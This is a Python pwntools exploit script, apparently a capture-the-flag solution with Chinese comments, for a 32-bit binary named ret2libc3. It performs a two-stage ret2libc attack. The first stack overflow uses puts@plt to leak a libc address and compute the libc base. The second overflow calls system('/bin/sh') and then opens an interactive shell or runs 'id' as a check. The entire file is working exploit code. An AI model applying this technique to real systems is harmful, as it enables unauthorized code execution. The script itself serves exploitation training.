#!/usr/bin/env python3
"""ret2libc3：二进制里既没有 system 也没有 "/bin/sh"。
第一步用 puts@plt 泄露 puts/__libc_start_main 的 GOT 内容，算出 libc 基址；
第二步再溢出一次，调用 libc 里的 system("/bin/sh")。。"""
import os
from pwn import *

context.update(arch='i386', os='linux', log_level='info')

BIN = './ret2libc3'
LIBC = os.environ.get('LIBC', './libc.so.6')     
RUNNER = os.environ.get('RUN32')
OFFSET = 0x70

elf = ELF(BIN, checksec=False)
libc = ELF(LIBC, checksec=False)
puts_plt = elf.plt['puts']
main_addr = elf.symbols['main']
got_start_main = elf.got['__libc_start_main']
print('puts@plt=%#x main=%#x __libc_start_main@got=%#x' % (puts_plt, main_addr, got_start_main))

argv = ([RUNNER] if RUNNER else []) + [BIN]
p = process(argv)

# ---- 第一次劫持：泄漏 libc 地址 ----
p.recvuntil(b'Can you find it !?')
p.sendline(flat(b'A' * OFFSET, puts_plt, main_addr, got_start_main))
leak = u32(p.recv(4))
libc_base = leak - libc.symbols['__libc_start_main']
system_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + next(libc.search(b'/bin/sh'))
print('leak=%#x  libc_base=%#x  system=%#x  binsh=%#x'
      % (leak, libc_base, system_addr, binsh_addr))

# ---- 第二次劫持：system("/bin/sh") ----
p.recvuntil(b'Can you find it !?')
p.sendline(flat(b'A' * OFFSET, system_addr, 0xdeadbeef, binsh_addr))
if os.environ.get('VERIFY'):
    p.sendline(b'echo PWNED_ret2libc3; id; exit')
    print(p.recvall(timeout=3).decode(errors='replace'))
else:
    p.interactive()
